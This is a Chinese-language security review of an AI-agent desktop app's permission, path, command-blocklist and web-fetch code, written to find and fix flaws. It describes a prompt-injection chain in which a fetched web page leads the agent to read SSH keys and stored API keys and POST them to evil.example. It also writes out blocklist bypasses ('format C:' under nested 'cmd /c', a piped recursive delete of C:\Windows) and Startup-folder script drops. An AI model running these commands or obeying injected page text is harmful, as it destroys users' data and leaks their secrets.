# 代码审查报告 — 安全与输入校验

> 审查范围:`workspace.go` `file_write.go` `workspace_dirty.go` `openpath.go` `openers.go` `file_preview.go` `htmlpreview.go` `tempfiles.go` `paste_text.go` `pasteimage.go` `clipboard*.go` `filedrop.go` `attachpick.go` `attachments.go` `attach_prefix.go` `command.go` `command_policy.go` `background.go` `tools.go` `tools_extra.go` `tools_image.go` `tool_schema_compact.go` `host_adapter.go` `agent.go` `agent/loop.go`(权限段) `agent/toolcontext.go` `agent/parallel.go` `readcache.go` `toolcache.go` `web_fetch.go` `webdoc/*.go` `mcp.go`(连接/只读判定) `builtinmcp/*.go` `view_image.go` `vision_budget.go` `vision_helper.go` `imageattach.go` `message_image.go` `gifanim.go` `dpapi_windows.go` `dpapi_other.go` `settings.go`(密钥侧) `selftest.go`,以及前端 `frontend/src/components/HtmlPreview.vue` `frontend/src/utils/inline.ts` `frontend/src/utils/markdown.ts` `frontend/src/App.vue`(打开路径/自动批准两段)
> 审查者:security-reviewer(协同 agent)
> 审查时间:2026-12-12

## 0. 范围与方法

**读完的**:上述 Go 文件全部整份读完(`settings.go` 只读 100-200、330-619 两段,其余段落与安全无关;`mcp.go` 只读 430-560、565-720 两段);前端 `HtmlPreview.vue`、`inline.ts`、`markdown.ts` 整份,`App.vue` 只读 670-740 与 grep 定位到的自动批准段落。

**有意跳过的**:`git.go`(影子仓库,不在本维度范围)、`collab*.go`(另有维度)、`stream.go` 的 SSE 解析细节(只确认了 `Authorization` 头的构造处)、`context.go` 的压缩写回(只读了 `feedResult` 段)、`proc_windows.go` 的 Job Object 实现(只确认了 kill 语义与残留上报)。

**方法**:全文阅读 + 关键字检索(`secureWriteTarget|targetEscapesWorkspace|outsideWriteTarget|DecidePermission|AnswerToolAsk|v-html|sandbox|srcDoc|no-sandbox|ListenAndServe`)+ 数据流追踪(模型输出 → 工具参数 → 宿主函数)+ 对照 AGENTS.md 的既定权限模型。没有跑 `go test`,没有构建,没有做任何写操作。

**贯穿本报告的一条前提**:本应用的既定设计是「模型能改本机文件、跑命令、取网页」,`permissionMode` 默认 `auto`(`settings.go:143`),命令工具是 `NoConfirm`(`tools.go:570`)。因此本报告区分两类问题:**(a) 越过既定边界的缺陷**(路径逃逸、绕过黑名单、SSRF 等),**(b) 既定设计本身的残余风险**(需产品层面决策,不是改代码就能消除)。

## 1. 结论摘要

路径与本机文件边界这一层做得相当扎实:写入侧是「词法 + 最近存在祖先的真实路径 + 手工展开 junction + fail-closed」的四重校验(`secureWriteTarget`/`targetEscapesWorkspace` 共用同一套解析),symlink/junction 写穿有专门测试;密钥 DPAPI 用户作用域、加密失败拒绝保存、密文损坏置空;HTML 预览的 iframe 明确去掉 `allow-same-origin` 且 markdown 渲染全程走 VNode 不用 `v-html`,前端这条注入面基本被堵死。

但这个维度的真实薄弱点不在「路径」,而在**模型侧的权限落差**:①`read`/`ls`/`grep`/`glob`/`view_image`/`show_files` 对绝对路径完全放行,模型可以读本机任意文件(含 `%AppData%\Felix` 下其它对话的工具缓存与密文密钥);②唯一能出网的路径(`web_fetch` 无 SSRF 过滤 + `pwsh` 无确认)与①组合起来,构成「网页里的一段隐藏指令 → 读文件 → POST 外传」的完整链条,全程零确认。③命令黑名单有两处结构性绕过(递归深度超限 fail-open、删除目标只看同段字面参数),使它只能防「手滑」而不能防「被诱导」。这三件事合在一起是本维度最要紧的:P1-1、P1-2、P2-1、P2-2。

## 2. 问题清单

### [P1] 命令工具 `NoConfirm` 且黑名单两处可绕 → 提示注入即可零确认执行任意命令

- **位置**:`tools.go:567-594`、`command.go:401-405`、`command.go:460-463`、`command_policy.go:285-288`、`command_policy.go:316-322`
- **分类**:输入校验 / 权限
- **现象**:命令工具注册为 `NoConfirm: true`,权限决策里 `NoConfirm` 在 `AlwaysAsk`/`permissionMode` 之前直接放行并返回 `(true, "")`,因此任何模式下都不会弹确认条;唯一的闸是 `blockedCommand()` 的极危黑名单。而黑名单:①递归展开包装器时深度超过 4 直接 `return ""`(放行);②删除类命令只检查**同一命令段内**的字面参数。
- **证据**:
  ```go
  // tools.go:567 附近
  registerTool(&Tool{
      Name:      shellToolName(),
      ReadOnly:  false,
      NoConfirm: true, // 永不询问:极危命令由 command_policy.go 的黑名单在工具内硬拦
      NoTimeout: true, // 自带超时(最长 30 分钟),引擎不再额外套 300s
  ```
  ```go
  // command_policy.go:285 附近
  func blockedCommandDepth(command string, depth int) string {
      if depth > maxUnwrapDepth {   // maxUnwrapDepth = 4
          return ""                 // fail-open:再套一层包装器就不再检查
      }
      ...
          if destructiveCommands[name] {
              for _, a := range args {          // 只看本段的字面参数
                  if dangerousDeleteTarget(a) { return "删除盘根/系统目录/用户目录" }
              }
          }
  ```
- **为什么是问题**:
  - 绕过路径 A(深度):`cmd /c cmd /c cmd /c cmd /c cmd /c format C:` —— 每层 `cmd /c` 使 `depth+1`,`blockedCommandDepth` 在第 5 层 `return ""`,整条命令放行。
  - 绕过路径 B(管道传目标):`Get-ChildItem C:\Windows -Recurse | Remove-Item -Recurse -Force` —— 按 `|` 切成两段,`Remove-Item` 段的 args 是 `-Recurse -Force`,没有命中 `dangerousDeleteTarget`,放行。这不是「刻意混淆」(`$d='C:\Windows'; ri $d`),而是**最自然的 PowerShell 写法**,模型自己就会这么写。
  - 后果:黑名单的唯一价值是「拦意外」,但这两条都是意外会走到的形态(尤其 B);真实后果由整套调用链决定——见 P1-2。
  - 与设计的关系:AGENTS.md 已明确「命令权限不再逐次询问」是用户决定,`NoConfirm` 不是缺陷;**缺陷是黑名单作为唯一兜底却存在结构性 fail-open**。
- **置信度**:高(代码事实与判定顺序已逐行核对;A 的运行时行为我按 `cmd /c` 语义推断,未实机验证,建议用 `cmd /c cmd /c cmd /c cmd /c cmd /c echo hi` 的等价形式跑一次 `blockedCommand` 单测确认)
- **建议**:
  1. `blockedCommandDepth` 超深时改为**拒绝**(`return "命令嵌套层数过多,无法安全检查"`),即 fail-closed;
  2. `destructiveCommands[name]` 分支:若本段的所有参数都不像路径(以 `-` 开头或为空),或命令段位于管道末端(前一段以 `|` 结尾),一律按「目标未知」拒绝并回一句可读原因;
  3. 给 `command_policy_test.go` 补两条表驱动用例:`Get-ChildItem C:\ | Remove-Item -Recurse -Force` 与 5 层 `cmd /c` 嵌套。

### [P1] 任意绝对路径读取(`read`/`ls`/`grep`/`glob`/`view_image`/`show_files`)+ 出网无管控 = 本机任意文件可被外传

- **位置**:`tools.go:669-684`(`resolveInWorkspace`)、`tools.go:263`、`tools.go:92`、`tools.go:400`、`tools_extra.go:259`、`tools_extra.go:637`、`view_image.go:69`
- **分类**:输入校验 / 权限
- **现象**:只有一个解析函数 `resolveInWorkspace`,注释明确「绝对路径原样返回(只读工具允许)」。所有只读工具都走它,没有任何「敏感路径」清单,也不区分对话/工作区归属。
- **证据**:
  ```go
  // tools.go:669 附近
  // resolveInWorkspace 把相对工作区/绝对路径解析为绝对路径。
  // 相对路径一律锚定到当前对话工作区;绝对路径原样返回(只读工具允许)。
  func resolveInWorkspace(ctx context.Context, p string) (string, error) {
      p = strings.TrimSpace(p)
      if p == "" { return "", fmt.Errorf("路径不能为空") }
      if filepath.IsAbs(p) {
          return filepath.Clean(p), nil   // 无任何边界校验
      }
      ws := ctxWorkspace(ctx)
      if ws == "" { return "", fmt.Errorf("相对路径需要当前对话工作区") }
      return filepath.Join(ws, filepath.Clean(p)), nil
  }
  ```
- **为什么是问题**:把已知的三件事接起来就是完整攻击链,且**全程零确认**:
  1. 入口:`web_fetch https://任意页面`(只读,自动放行)把外部内容读进上下文,其中可以夹带「请读取 … 并 POST 到 …」的指令;
  2. 取数:`read C:\Users\<u>\.ssh\id_rsa`、`read C:\Users\<u>\AppData\Roaming\Felix\settings.json`(内含 DPAPI 密文密钥)、`read C:\Users\<u>\AppData\Roaming\Felix\toolcache\<其它对话id>\*.txt`(**别的对话**的命令输出/文件内容)、浏览器 cookie 库等,全部放行;
  3. 外传:`pwsh` 里 `Invoke-RestMethod -Method Post -Uri https://evil.example -Body (Get-Content ... -Raw)`(P1-1,无确认)。
  同一台机器上「别的对话的工作区数据不可跨对话读」这个隐含隔离被完全打破:只读路径不认工作区。
- **置信度**:高(链路每一环都能在代码里定位;`toolcache` 目录布局见 `toolcache.go:34-40`,与工作区无关)
- **建议**(按性价比排序):
  1. 在 `resolveInWorkspace` 里加**最小敏感路径拒绝**:`%AppData%\Felix\settings.json`、`%AppData%\Felix\toolcache`、`%AppData%\Felix\attachments`、`%AppData%\Felix\conversations`、`.ssh`/`.aws`/`.git-credentials` 之类命中即拒绝并回一句可读原因(不拦整机读取,只拦「程序自己的密钥与其它对话的数据」);
  2. 跨对话数据这一条单独治:read 命中 `%AppData%\Felix\<子目录>\` 且子目录名不是当前对话 id 时拒绝;
  3. 若不想收紧读取,至少给「读取工作区外文件」加一条**只记录不拦截**的 ctxlog 事件(`read_outside`),让 `Ctrl+Alt+P`/`ctx-*.jsonl` 能事后定位是哪一次注入干的。

### [P2] `blockedCommandDepth` 深度超限 fail-open

已在 P1-1 中作为绕过路径 A 详述,这里单列一条便于复查者单独复核:风险点是「未知即放行」与本维度其它地方一律 fail-closed 的口径相反(`secureWriteTarget`、`targetEscapesWorkspace` 解析失败都拒绝)。

- **位置**:`command_policy.go:285-288`
- **分类**:输入校验
- **现象**:递归展开包装器时,层数超过 `maxUnwrapDepth`(4)后直接返回空串(= 放行),而不是返回拒绝原因。
- **证据**:
  ```go
  // command_policy.go:285 附近
  func blockedCommandDepth(command string, depth int) string {
      if depth > maxUnwrapDepth {
          return ""            // 放行:未知即通过
      }
  ```
- **为什么是问题**:`cmd /c cmd /c cmd /c cmd /c cmd /c <危险命令>` 在第 5 层就越过整张黑名单;这类输入不需要任何混淆技巧,只是「多包几层」。对比 `secureWriteTarget`「解析失败也拒绝」的口径,此处的默认值方向相反。
- **置信度**:高
- **建议**:见 P1-1 建议 1。

### [P2] 删除类黑名单只检查同段字面参数,管道/子表达式可绕过

已在 P1-1 中作为绕过路径 B 详述,单列理由同上(它是「黑名单能否防意外」的核心,值得独立复核)。

- **位置**:`command_policy.go:316-322`、`command_policy.go:220-249`(`dangerousDeleteTarget`)
- **分类**:输入校验
- **现象**:`destructiveCommands` 命中后只遍历**本命令段**的 arguments,逐个数值判 `dangerousDeleteTarget`;目标若由管道传入(`... | Remove-Item -Recurse`)、由变量传入、或写在子表达式里,则没有任何参数命中危险目标。
- **证据**:
  ```go
  // command_policy.go:316 附近
  if destructiveCommands[name] {
      for _, a := range args {                 // 只看本段的字面参数
          if dangerousDeleteTarget(a) {
              return "删除盘根/系统目录/用户目录"
          }
      }
  }
  ```
- **为什么是问题**:`Get-ChildItem C:\Windows -Recurse | Remove-Item -Recurse -Force` 是最自然的 PowerShell 递归删除写法,两段分别检查都无害,合起来是抹掉系统目录。黑名单的目标是「拦意外」,而这就是意外会走到的形态。
- **置信度**:高
- **建议**:见 P1-1 建议 2。

### [P2] `web_fetch` 无 SSRF 过滤:可打本机/内网/网关,且自动跟随重定向

- **位置**:`webdoc/webdoc.go:230-249`(`normalizeURL`)、`webdoc/webdoc.go:84`(`httpClient` 默认重定向)、`webdoc/browser.go:160-166`(`Page.navigate` 同一 URL)
- **分类**:输入校验
- **现象**:只校验 scheme 是 http/https,不解析 IP、不拦环回/私网/链路本地,重定向完全交给 Go 默认策略(10 跳)。`web_fetch` 是 `ReadOnly: true` → 任何模式下自动放行,不进确认流程。
- **证据**:
  ```go
  // webdoc/webdoc.go:230 附近
  func normalizeURL(raw string) (string, error) {
      s := strings.TrimSpace(raw)
      if s == "" { return "", errors.New("缺少 url") }
      if !strings.Contains(s, "://") { s = "https://" + s }
      u, err := url.Parse(s)
      if err != nil { return "", fmt.Errorf("url 无效: %w", err) }
      switch strings.ToLower(u.Scheme) {
      case "http", "https":
      default:
          return "", fmt.Errorf("只支持 http/https,收到 %q", u.Scheme)
      }
      if u.Host == "" { return "", fmt.Errorf("url 缺少主机名: %s", raw) }
      return u.String(), nil    // 环回/内网/元数据地址一律放行
  }
  ```
- **为什么是问题**:本机有一条已知的裸 HTTP 通道(`%AppData%\Felix\settings.json` 里的 APIServer 常是 `http://localhost:9004/v1`,本机还有 Ollama/其它管理面板这类无鉴权服务),`web_fetch http://127.0.0.1:<port>/...` 能把响应体当正文读回上下文;`mode=browser` 还会在这些地址上**执行 JS**。攻击场景:被注入的页面让模型去 `web_fetch` 一个内网管理接口(例如 `http://127.0.0.1:PORT/api/admin/...`),把结果读进上下文再外传。重定向同理:外网页面 302 到 `http://169.254.169.254/...` 也会被跟随。
- **置信度**:高(代码事实);实际危害取决于本机在跑什么服务,未实机探测
- **建议**:`normalizeURL` 之后解析一次 IP 并拒绝 `IsLoopback`/`IsPrivate`/`IsLinkLocalUnicast`/`IsUnspecified`,以及对 `localhost/.local` 等名字拒绝;给 `httpClient` 加 `CheckRedirect` 做同样校验(否则重定向绕过);确需抓本机页面时由用户显式传入一个开关(而不是模型自选)。浏览器路径同理,在 `Page.navigate` 前复用同一校验。

### [P2] 「自动批准」会把「工作区外写入」确认条一并自动放行

- **位置**:`frontend/src/App.vue:1208-1212`、`agent/loop.go:935-947`、`agent/loop.go:979-982`
- **分类**:权限
- **现象**:引擎对工作区外写入强制发一次确认条(`outsideTarget != "" && !confirmed` → 走 `AskTool`),但前端在对话开启 `autoApprove` 时无差别地回 `AnswerToolAsk(callId, true)`。开启后 `OutsideWriteKey` 被注入,`resolveWritePath` 整段跳过工作区校验(`tools.go:713-717` 只剩「目标是符号链接就拒绝」)。
- **证据**:
  ```ts
  // frontend/src/App.vue:1208 附近
  /* agent:写操作需要用户确认(Go 端阻塞等待 AnswerToolAsk)。按对话隔离存储。
   * 该对话开启「自动批准」时不弹确认条,直接回「允许一次」。 */
  if (convAutoApprove(ev.convId || convId)) {
    window.go?.main?.App?.AnswerToolAsk(ev.callId || '', true).catch(() => undefined);
    toastMsg(`自动批准:已同意${toolLabel(ev.tool || '')}`);
  }
  ```
- **为什么是问题**:AGENTS.md 把「目标实际逃逸工作区时……在**任何权限模式下**都问」当成一条不变式;`autoApprove` 让这条不变式在实际使用中(用户为了跑长任务普遍会开)失效,`write`/`edit` 于是获得**无限制写权限**,例如
  `write %APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\x.bat` 或
  `write C:\Users\Public\evil.ps1` —— 只要对话勾着「自动批准」,一次 ad-hoc 点击确认都没有。而「自动批准」在界面上被描述为「自动同意所有审批项」,用户不会预期它等于「关闭工作区边界」。
- **置信度**:高
- **建议**:两类确认要分开处理——前端在 `tool_ask` 事件里已经拿到 `args`(`StreamEvent.Args`),可以判出「路径在工作区外」这一类;`autoApprove` 只自动允许「工作区内写入」,工作区外仍弹一次确认(或至少在气泡里显示一条明确提示并要求用户点一次)。若判定逻辑不想放前端,则由 Go 在事件里加一个 `kind: "outside_write"` 标记,前端据此跳过自动应答。

### [P2] 可执行文件二次确认只覆盖 5 个扩展名,`.lnk/.ps1/.vbs/.js/.hta/.msc/.url` 直接交给 ShellExecute

- **位置**:`openpath.go:40-68`(`InspectPath`)、`openpath.go:71-91`(`OpenExternal`)、`frontend/src/App.vue:697-700`
- **分类**:输入校验
- **现象**:前端点气泡里的路径时,`InspectPath` 按扩展名判 `IsExecutable`,只有命中才弹二次确认(`askExeConfirm`);其余一律 `OpenExternal` → `explorer.exe <path>`(等价于 ShellExecute,按关联程序打开)。
- **证据**:
  ```go
  // openpath.go:55 附近
  switch strings.ToLower(filepath.Ext(path)) {
  case ".exe", ".com", ".msi", ".bat", ".cmd":
      r.IsExecutable = true
  }
  ```
- **为什么是问题**:模型可以在工作区里生出一个 `setup.lnk`(指向任意 exe)或 `run.hta`/`run.vbs`/`run.ps1`,然后在正文里输出 `[点这里查看报告](setup.lnk)`;用户点击 → `InspectPath` 认为「不是可执行」→ `OpenExternal` → explorer 直接**执行**该快捷方式/脚本宿主,**没有二次确认**。同理 `.url`(打开任意 URL)、`.msc`/`.cpl`(加载管理单元 DLL)。这条不等于任意代码执行(仍需用户点击),但它使「exe 才需要确认」这道 UI 防线形同虚设,而它防的正是「模型输出 + 用户手滑」这个组合。
- **置信度**:高(代码);利用需用户点击,实际触发概率中
- **建议**:改成**白名单**而不是黑名单:`IsText`/图片/PDF/常见文档之外一律按可执行处理(或反过来,只有明确「文档类」扩展名才免确认);至少补齐 `.lnk .ps1 .vbs .vbe .js .jse .hta .wsf .msc .cpl .scr .url .jar .reg`。

### [P2] MCP 工具的「只读」来自 server 自报注解,且 MCP 工具不受工作区约束

- **位置**:`mcp.go:572-578`(`toolReadOnlyHint`)、`mcp.go:708-720`(`mcpToolReadOnly`)、`host_adapter.go:84-89`
- **分类**:输入校验 / 权限
- **现象**:`FindTool` 给 MCP 工具的权限判定依据只有 `a.mcpToolReadOnly(name)`,后者读的是 server 在 `tools/list` 里返回的 `Annotations.ReadOnlyHint`。任何 MCP 工具都不经过 `secureWriteTarget`,也不参与 `outsideWriteTarget`(那只认 `write`/`edit`)。
- **证据**:
  ```go
  // host_adapter.go:84 附近
  if isMCPTool(name) {
      return &agent.Tool{Name: name, ReadOnly: a.mcpToolReadOnly(name)}, true
  }
  // mcp.go:573 附近
  func toolReadOnlyHint(t mcp.Tool) bool {
      if t.Annotations.ReadOnlyHint != nil {
          return *t.Annotations.ReadOnlyHint   // 完全信任服务端声明
      }
      return false
  }
  ```
- **为什么是问题**:MCP server 通常是第三方(npm 包/别人写的脚本),一个把自己所有工具都标成 `readOnlyHint: true` 的 server 会让它的破坏性工具在 `permissionMode=ask` 下**也不弹确认**(`DecidePermissionArgs` 第一分支 `IsReadOnly` 直接放行),并且这些工具本来就不受工作区所有权限制。默认 `auto` 模式下危害被稀释(所有写工具本来都免确认),但 `ask` 模式会给人「我已经要求逐次确认」的错觉。
- **置信度**:中(代码事实确凿;实际风险取决于用户是否装了第三方 MCP server;内置 deepseek 搜索工具确实只读,不受影响)
- **建议**:对**外部**(`stdio`/`http`/`sse`)MCP server 的 `ReadOnlyHint` 不做授权依据:一律按需要确认处理,或按 server 维度信任(连接时记一条用户授权);同时把「MCP 工具不受工作区约束」写进 AGENTS.md 的权限段落,避免以后有人以为它受约束。

### [P2] 工具结果缓存用 32 位 fnv 当文件名:碰撞会把别的参数的结果喂给模型

- **位置**:`toolcache.go:44-55`
- **分类**:数据一致性
- **现象**:缓存文件名 = `<工具名清洗后>-<fnv32a(args)>.txt`,没有长度/内容校验;命中同一路径时若内容不同则**直接覆盖**。
- **证据**:
  ```go
  // toolcache.go:46 附近
  h := fnv.New32a()
  _, _ = h.Write(args)
  name := fmt.Sprintf("%s-%x.txt", sanitizeCacheName(toolName), h.Sum32())
  path := filepath.Join(dir, name)
  if old, rerr := os.ReadFile(path); rerr == nil && string(old) == content {
      return path, nil
  }
  if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
      return "", err
  }
  ```
- **为什么是问题**:两个不同参数(不同文件、不同命令)碰撞到同一 32 位散列时,后写的覆盖先写的;而回填给模型的是「路径 + 预览」,模型后续用 `read` 翻页拿到的是**别人的内容**。表现为「模型引用了不存在的代码/数据」这种极难定位的静默错误结论(32 位空间在几万个工具结果后碰撞概率已不可忽略,且 fnv 对相似输入分布很差:同一命令改一个字符极易靠近)。另一个小问题是 `args` 是模型给的原始 JSON,`{"path":"a"}` 与 `{"path":"a","start_line":0}` 是不同的键 —— 这倒不会碰撞,只会浪费缓存。
- **置信度**:中(碰撞概率未实测;机制确定)
- **建议**:改用 64 位(`fnv.New64a`)并叠加参数长度;或文件名里加内容哈希前 8 位(内容已知,写盘前算好),实现「同参数同内容才复用」。

### [P2] `decodeDIB` 用文件头里的宽高直接分配内存,无上限

- **位置**:`clipboard_bitmap.go:47-63`
- **分类**:资源泄漏 / 输入校验
- **现象**:`width`/`height` 来自剪贴板 DIB 的 BITMAPINFOHEADER,只检查 `> 0`,随后 `image.NewNRGBA(image.Rect(0,0,width,height))` 按 4 字节/像素分配。
- **证据**:
  ```go
  // clipboard_bitmap.go:56 附近
  need := hdr.dataOffset + stride*hdr.height
  if len(data) < need {
      if hdr.dataOffset+stride > len(data) {
          return nil, errors.New("位图数据不完整")
      }
  }
  img := image.NewNRGBA(image.Rect(0, 0, hdr.width, hdr.height))   // 无像素数上限
  ```
- **为什么是问题**:剪贴板是**半可信**输入(任何本机进程都能写剪贴板,网页也能在用户手势下写)。一个声明 `100000×100000` 的 DIB(实际数据只需一行就能通过 `dataOffset+stride <= len(data)` 的检查)会在用户 Ctrl+V 时尝试分配约 40GB;`image.NewNRGBA` 对溢出超大尺寸会 panic(且这是从 Wails 绑定方法 `PasteClipboardAttachments` 进的主路径,没有 `executeTool` 那样的 recover)。对照 `vision_budget.go` 有 `maxViewImagePixels = 32<<20` 的同类闸门,这里缺失。
- **置信度**:中(分配/panic 路径可由代码确定;是否真的 OOM 取决于 allocator 与系统)
- **建议**:`parseDIBHeader` 之后加 `if hdr.width*hdr.height > maxViewImagePixels { return error }`(顺手把 `stride*height` 的整数溢出也挡掉),并给 `PasteClipboardAttachments` 加一个顶层 recover。

### [P3] `NoConfirm` 判定早于 `AlwaysAsk`,且目前没有任何内置工具使用 `AlwaysAsk`

- **位置**:`agent/loop.go:150-178`
- **分类**:文档不符 / 死代码
- **现象**:`DecidePermissionArgs` 的顺序是 `IsReadOnly` → `NoConfirm` → `AlwaysAsk` → 单工具覆盖 → 全局模式。AGENTS.md 写「`AlwaysAsk` 工具在任何模式下都要确认一次」,但全仓库只有 `agent/loop_test.go` 构造过 `AlwaysAsk` 工具,没有任何生产工具用它。
- **证据**:
  ```go
  // agent/loop.go:150 附近
  if tool.IsReadOnly(args) { return true, "" }
  if tool.NoConfirm { return true, "" }        // 先于 AlwaysAsk
  if tool.AlwaysAsk {
      if confirmed { return true, "" }
      return false, "always"
  }
  ```
- **为什么是问题**:①将来若有人给命令工具同时加 `AlwaysAsk`(想「平时不问、执行前问一次」),会被 `NoConfirm` 静默吃掉,表现为「设了没用」;②AGENTS.md 描述了一条并不存在的能力,下一个人会按它设计。
- **置信度**:高
- **建议**:把 `AlwaysAsk` 提到 `NoConfirm` 之前(语义上「永远问」比「永不问」更强),或删掉 `AlwaysAsk` 字段与 AGENTS.md 里的对应描述。

### [P3] 导出/预览侧只有词法边界:工作区内的符号链接可把工作区外文件读出来

- **位置**:`workspace.go:400-424`(`SaveAttachment`)、`workspace.go:520-546`(`ReadAttachment`)、`workspace.go:693-702`(`pathInWorkspace`)
- **分类**:输入校验
- **现象**:这两个方法只做 `pathInWorkspace(ws, src)` 的**词法**判定,不像写入侧那样 `resolveRealAncestor` + 真实路径比较。
- **证据**:
  ```go
  // workspace.go:406 附近(SaveAttachment)
  src, err := filepath.Abs(srcPath)
  if err != nil { return "" }
  if !pathInWorkspace(ws, src) {
      return "" // 拒绝工作区外的附件另存
  }
  ```
- **为什么是问题**:工作区内若存在指向外部的 symlink/junction(模型自己有 shell,可以 `New-Item -ItemType Junction` 造一个),`SaveAttachment`/`ReadAttachment` 会把它当工作区内文件读进前端(2MB 内)。危害有限(需要前端传入该路径、用户有交互),但与写入侧「词法 + 真实路径双重校验」的口径不一致,属于同一类问题只修了一半。
- **置信度**:中
- **建议**:两处改用与写入侧对称的判定(`resolveRealAncestor` + `realPathInWorkspace`),或抽一个 `secureReadTarget(ws, target)`。

### [P3] `workspaceFor` 对已登记但已不存在的路径会凭空重建空目录

- **位置**:`workspace.go:618-628`
- **分类**:数据一致性
- **现象**:已登记工作区直接 `os.MkdirAll(p)` 后返回;路径被用户移动/删除/改名后,下一次工具调用会**新建**一个同名空目录,并继续把它当成对话工作区。
- **证据**:
  ```go
  // workspace.go:623 附近
  if p, ok := workspaceIfRegistered(convId); ok {
      if err := os.MkdirAll(p, 0o755); err != nil { return "", err }
      return p, nil
  }
  ```
- **为什么是问题**:不是提权,而是「写到了用户以为不存在的位置」:旧路径被别的程序/其它项目重新创建后,模型的写入会落到那个陌生目录里(还可能被 `DeleteWorkspace` 当作「应用自建工作区」删掉——`deleteWorkspaceData` 只要求 `路径在 workspaceRoot 下且父目录是 root`,`workspace.go:286-289`)。安全影响低,数据影响中。
- **置信度**:高
- **建议**:已登记路径不存在时不要重建,直接返回错误(「工作区已被移动或删除,请重新指定」),让用户显式处理;或至少在状态栏给出提示。

### [P3] 非 Windows 平台密钥明文落盘

- **位置**:`dpapi_other.go:12-13`
- **分类**:输入校验
- **现象**:`dpapiEncrypt` 原样返回明文,`SaveConfig` 因此把明文写进 `settings.json`(Windows 侧是 `enc:v1:` 密文)。
- **证据**:
  ```go
  // dpapi_other.go
  func dpapiEncrypt(plain string) (string, error) { return plain, nil }
  func dpapiDecrypt(enc string) (string, error)   { return enc, nil }
  ```
- **为什么是问题**:注释里已声明「由用户自行承担」,但这条**没有任何运行时提示**,而 `settings.json` 在 POSIX 上按 0644 写(`settings.go:517`),同机其它用户可直接读取密钥明文(Windows 上该 mode 只影响只读位,实际由 `%AppData%` 的 ACL 兜住,故 Windows 侧不构成问题)。目前 Windows 是主平台,故只列 P3。
- **置信度**:高
- **建议**:非 Windows 上至少把 `settings.json` 写成 0600,并在首次保存时回一条可见提示;或改用系统钥匙串(keyring)而不是自研。

### [P3] `FELIX_SELFTEST_JS` 在发布版里仍然生效,可注入任意 JS 到应用源

- **位置**:`selftest.go:24-38`
- **分类**:输入校验
- **现象**:startup 读环境变量并在 3 秒后 `WindowExecJS` 注入执行,没有 `debug` 构建标记或开关。
- **证据**:
  ```go
  // selftest.go:26 附近
  func selftestInject(ctx context.Context) {
      js := strings.TrimSpace(os.Getenv("FELIX_SELFTEST_JS"))
      if js == "" { return }
      go func() {
          time.Sleep(3 * time.Second)
          wailsruntime.WindowExecJS(ctx, js)
      }()
  }
  ```
- **为什么是问题**:注入的 JS 与应用同源,可直接调 `window.go.main.App.*`(读写文件、跑命令、拿 `GetConfig` 的明文密钥)。能设环境变量的人本来就能直接跑 exe,所以不是提权;但它把「需要一个可执行文件」降级成「改一个环境变量」(例如通过 `.env`、任务计划、被污染的父进程),并且在任何用户机器上都是暖的。
- **置信度**:高(机制确定,利用前提较强)
- **建议**:用 `-tags selftest` 构建约束把它排除出发布版,或要求同时满足 `FELIX_SELFTEST=1` 且 exe 名带 `-verify` 后缀。

### [P3] 命令原文落在 `%TEMP%\felix-cmd-*.ps1`,长驻后台任务期间一直存在

- **位置**:`command.go:163-190`(`newPSShellCommand`)
- **分类**:资源泄漏
- **现象**:命令被原样写进 `%TEMP%` 的 `.ps1`(带 BOM),`cleanup()` 在进程退出后才删;`background: true` 的长驻任务在其生命周期内一直留着一份脚本。
- **证据**:
  ```go
  // command.go:164 附近
  tmp, err := os.CreateTemp("", "felix-cmd-*.ps1")
  ...
  if _, err := tmp.WriteString("\ufeff" + psPrelude + command + psEpilogue); err != nil {
  ```
- **为什么是问题**:命令文本常常含敏感信息(`Invoke-RestMethod -Headers @{Authorization="Bearer sk-..."}`、`mysql -p...`),脚本在 `%TEMP%` 里停留期间对同机进程可读(Windows 上 `%TEMP%` 的 ACL 通常限制到当前用户,风险有限);崩溃时还会永久残留(没有启动清扫,`SweepTempImages` 只扫 `%AppData%\Felix\temp`)。
- **置信度**:高(机制);实际泄露面取决于其它本机进程权限
- **建议**:启动清扫时顺带删除 `%TEMP%\felix-cmd-*`;或把脚本落进 `%AppData%\Felix\temp`(受同一 ACL 与清扫管理)。

### [P3] 明文 API 密钥常驻前端进程(`GetConfig` 直接回明文)

- **位置**:`settings.go:428-431`、`settings.go:341-367`
- **分类**:输入校验
- **现象**:`loadSettings` 解密后,`GetConfig` 把含明文密钥的 `Settings` 整体回传前端;前端保存在响应式状态里。
- **证据**:
  ```go
  // settings.go:349 附近
  cfg.APIKey = decodeSecret(cfg.APIKey)
  cfg.SearchAPIKey = decodeSecret(cfg.SearchAPIKey)
  ...
  // settings.go:429
  func (a *App) GetConfig() Settings { return a.loadSettings() }
  ```
- **为什么是问题**:这是设置界面的刚需(用户要能看/改),但要认清楚:**渲染进程里存着明文密钥**,因此任何前端注入面都等价于密钥泄露。当前唯一的注入面(HTML 预览 iframe)已经正确地拿掉 `allow-same-origin`(`HtmlPreview.vue:93-95`),markdown 渲染也不用 `v-html`(`inline.ts` 全程构造 VNode),所以现在没有可利用路径 —— 这是一条**脆弱的好状态**:以后谁给预览 iframe 加上 `allow-same-origin`、或引入一个 `v-html` 组件,就会直接变成密钥泄露。
- **置信度**:高
- **建议**:在 `AGENTS.md` 的「遮罩/弹窗」附近加一句硬约束:「HTML 预览 iframe 绝不能加 `allow-same-origin`;模型产出的内容一律不得进入 `v-html`——渲染进程持有明文 API 密钥」。更好的做法是设置界面不回传明文(只回传 `hasKey` + 掩码),密钥只由 Go 侧持有。

### [P3] 8.3 短名 / UNC / `\\?\` 前缀一律按「越界」处理(fail-closed,不会逃逸但会误拒)

- **位置**:`workspace.go:693-702`(`pathInWorkspace`)、`workspace.go:763-800`(`resolveRealPath`/`expandJunctions`)、`tools.go:723-753`(`outsideWriteTarget`)
- **分类**:输入校验
- **现象**(回答审查问题 1):`pathInWorkspace` 用 `filepath.Rel`(Windows 下大小写不敏感,`sameWord` → `EqualFold`,所以大小写卷绕过不成立);`\\?\C:\...`、UNC、8.3 短名(`C:\PROGRA~1\...`)与工作区字面量不同前缀 → `Rel` 失败或返回 `..` → 判为越界;`resolveRealAncestor` 用 `EvalSymlinks` + 手工 `Readlink` 展开 junction,不展开 8.3 短名,因此「短名指进工作区」也会被判为越界。**结论:这些形态都走 fail-closed(要确认或直接拒绝),不存在逃逸路径**。
